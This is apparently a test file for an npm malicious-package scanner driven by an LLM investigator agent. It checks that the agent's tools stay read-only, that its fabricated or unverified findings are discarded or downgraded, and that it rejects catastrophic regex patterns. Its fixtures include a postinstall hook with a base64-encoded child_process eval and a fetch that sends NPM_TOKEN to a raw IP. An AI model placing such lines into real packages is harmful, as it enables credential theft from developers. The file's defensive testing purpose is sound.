import test from 'node:test';
import assert from 'node:assert/strict';
import { PackageFiles } from '../../src/engine/files.js';
import { investigate, makeTools, findingsExcerpt } from '../../src/engine/investigate/agent.js';

const pkgOf = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v), v.length); return p; };
const call = (name, args) => ({ choices: [{ message: { tool_calls: [{ id: name, function: { name, arguments: JSON.stringify(args) } }] } }] });

test('tools are read-only and static: decode flags execution, url_intel never contacts the host', async () => {
  const pkg = pkgOf({ 'package.json': '{"scripts":{"postinstall":"node a.js"}}', 'a.js': 'const x=Buffer.from("ZXZhbChyZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykp","base64")' });
  const t = makeTools(pkg, { installFiles: ['a.js'] });
  assert.match(t.list_files(), /a\.js .*\[runs at install\/import\]/);
  assert.match(t.decode({ text: 'ZXZhbChyZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykp', encoding: 'base64' }), /contains code execution/);
  assert.match(await t.url_intel({ url: 'https://abc.trycloudflare.com/x' }), /throwaway.*\n\(not contacted\)/s);
  assert.match(await t.url_intel({ url: 'http://45.9.1.2/p' }), /raw public IP/);
  assert.match(t.grep({ pattern: '(a+)+$' + 'x'.repeat(300) }), /too long/);
});

test('agent loop: findings must point at lines it read; malicious without checked finding becomes suspicious', async () => {
  const pkg = pkgOf({ 'package.json': '{}', 'a.js': 'line1\nfetch("http://1.2.3.4/", {body: process.env.NPM_TOKEN})\n' });
  const script = [call('read_file', { path: 'a.js' }), call('finish', { findings: [{ path: 'a.js', line: 2, claim: 'sends NPM_TOKEN to raw IP' }, { path: 'b.js', line: 1, claim: 'made up' }], verdict: 'malicious', confidence: 0.9, category: 'credential_theft', summary: 's' })];
  let i = 0; const chat = async () => script[i++];
  const r = await investigate({ name: 'x', version: '1.0.0', ecosystem: 'npm' }, pkg, chat, { maxSteps: 4 });
  assert.equal(r.verdict, 'malicious'); assert.equal(r.findings.length, 1); assert.match(r.findings[0].code, /NPM_TOKEN/);
  assert.match(findingsExcerpt(r).lines[0], /^a\.js:2: fetch/);
  let j = 0; const lazy = async () => [call('finish', { findings: [{ path: 'a.js', line: 2, claim: 'never read' }], verdict: 'malicious', confidence: 0.9, summary: 's' })][j++];
  assert.equal((await investigate({ name: 'x', version: '1', ecosystem: 'npm' }, pkg, lazy)).verdict, 'suspicious');
});

test('agent is forced to finish on the last step', async () => {
  const pkg = pkgOf({ 'a.js': 'x' });
  const seen = [];
  const chat = async req => { seen.push(req.tool_choice); return req.tool_choice?.function?.name === 'finish' ? call('finish', { findings: [], verdict: 'benign', confidence: 0.6, summary: 'nothing' }) : call('list_files', {}); };
  const r = await investigate({ name: 'x', version: '1', ecosystem: 'npm' }, pkg, chat, { maxSteps: 2 });
  assert.equal(r.verdict, 'benign'); assert.equal(seen.length, 3); assert.equal(r.steps, 2);
});

test('grep refuses catastrophic patterns from the model', () => {
  const t = makeTools(pkgOf({ 'a.js': 'a'.repeat(50) + '!' }));
  assert.match(t.grep({ pattern: '(a+)+$' }), /nested quantifier/);
  assert.match(t.grep({ pattern: '(\\w*)*x' }), /nested quantifier/);
  assert.match(t.grep({ pattern: 'a{3}!' }), /a\.js:1/);
});
